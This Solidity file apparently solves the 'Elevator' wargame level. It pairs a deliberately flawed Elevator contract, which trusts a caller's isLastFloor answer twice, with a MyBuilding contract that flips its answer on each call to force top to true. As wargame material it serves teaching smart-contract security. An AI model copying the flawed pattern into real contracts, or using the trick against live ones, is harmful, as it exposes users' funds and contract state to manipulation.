// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface Building {
    function isLastFloor(uint256) external returns (bool);
}

contract Elevator {
    bool public top;
    uint256 public floor;

    function goTo(uint256 _floor) public {
        Building building = Building(msg.sender);

        if (!building.isLastFloor(_floor)) {
            floor = _floor;
            top = building.isLastFloor(floor);
        }
    }
}

contract MyBuilding is Building {
    bool public toggle;
    Elevator public elevator;

    function isLastFloor(uint256 _num) external override returns (bool) {
        toggle = !toggle;
        return !toggle;
    }

    function callEleveator(address _elevator) public {
        elevator = Elevator(_elevator);
        elevator.goTo(1);
    }
}
